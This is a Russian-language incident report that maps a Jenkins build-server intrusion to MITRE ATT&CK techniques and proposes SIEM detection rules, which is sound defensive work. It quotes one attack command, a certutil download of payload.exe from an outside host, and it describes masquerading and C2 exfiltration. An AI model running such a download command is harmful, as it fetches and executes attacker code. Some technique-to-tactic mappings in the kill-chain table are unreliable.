# MITRE ATT&CK Mapping

**Инцидент:** INC-2026-07-22-001
**Платформа:** Windows Server (build-сервер)
**Всего техник:** 8 подтверждённых + 2 на углублённую проверку

---

## Подтверждённые техники

| Technique ID | Название | Описание в контексте инцидента |
|---|---|---|
| **T1105** | Ingress Tool Transfer | Загрузка payload.exe через `certutil -urlcache -split -f http://temp-share.xyz/payload.exe` |
| **T1059.003** | Command and Scripting Interpreter: Windows Command Shell | Выполнение `cmd.exe /c` для запуска certutil из java-процесса |
| **T1140** | Deobfuscate/Decode Files or Information | certutil используется как легитимный инструмент для скрытой загрузки |
| **T1036.005** | Masquerading: Match Legitimate Name or Location | Переименование payload.exe → svchost.exe для маскировки под системный процесс |
| **T1071.001** | Application Layer Protocol: Web Protocols | HTTPS-канал для C2 на порт 8443 |
| **T1571** | Non-Standard Port | Использование 8443 вместо стандартного 443 для обхода простых правил FW |
| **T1005** | Data from Local System | Чтение application.properties, google-services.json, customer_pii_sample.csv |
| **T1041** | Exfiltration Over C2 Channel | Передача прочитанных файлов через тот же C2-канал |
| **T1027** | Obfuscated Files or Information | Self-signed сертификат на C2-сервере (обфускация канала) |

---

## На углублённую проверку

| Technique ID | Название | Что проверить |
|---|---|---|
| **T1098** | Account Manipulation | Были ли модифицированы учётные записи Jenkins (новые пользователи, изменённые credentials) |
| **T1078** | Valid Accounts | Вероятная компрометация учётной записи Jenkins или кража API-токенов |

---

## Сценарий атаки по тактикам (Kill Chain)

```
TACTIC              TECHNIQUE              DESCRIPTION
─────────────────────────────────────────────────────────────────────
Initial Access   →  T1078?                Compromised Jenkins account/token
Execution        →  T1059.003             cmd.exe spawned by Java process
Persistence      →  T1098?                Check for modified Jenkins creds
Defense Evasion  →  T1036.005             svchost.exe masquerading
                 →  T1140                 certutil as legit tool abuse
                 →  T1027                 Self-signed cert on C2
Credential Acc. →  T1005                  Read credentials from files
Discovery        →  T1005                  File system scanning for secrets
Collection       →  T1005                  Gathered PII, API keys, DB creds
Command & Control→ T1071.001 + T1571     HTTPS C2 on port 8443
Exfiltration     →  T1041                  2.1 GB over C2 channel
Ingress Transfer →  T1105                  certutil download of payload
```

---

## Анализ паттерна

Этот паттерн близок к:
- **Kinsing-подобным ботнетам** — эксплуатация CI/CD для initial access, загрузка malware через certutil
- **Mirai-ботнетам** — initial access через скомпрометированные сервисы
- **Supply-chain атакам через Jenkins** — компрометация build-сервера для доступа к артефактам сборки

Прямого сопоставления с конкретной APT-группой пока нет, требуется анализ бинарника (reverse engineering в Ghidra).

---

## Рекомендации по улучшению детекции

| Technique | Что добавить в SIEM |
|---|---|
| T1105 | Sigma-правило на `certutil.exe -urlcache` с внешними URL |
| T1059.003 | Мониторинг cmd.exe, запущенного из java-процессов |
| T1036.005 | Алерт на svchost.exe из нетипичных директорий (не System32) |
| T1571 | Алерт на исходящий трафик на порты ≠ 80/443/53/123 |
| T1005 | DLP-правила на чтение файлов с секретами (ключи, .env, credentials) |
| T1041 | NetFlow-анормалии: >1 ГБ/час исходящего с build-серверов |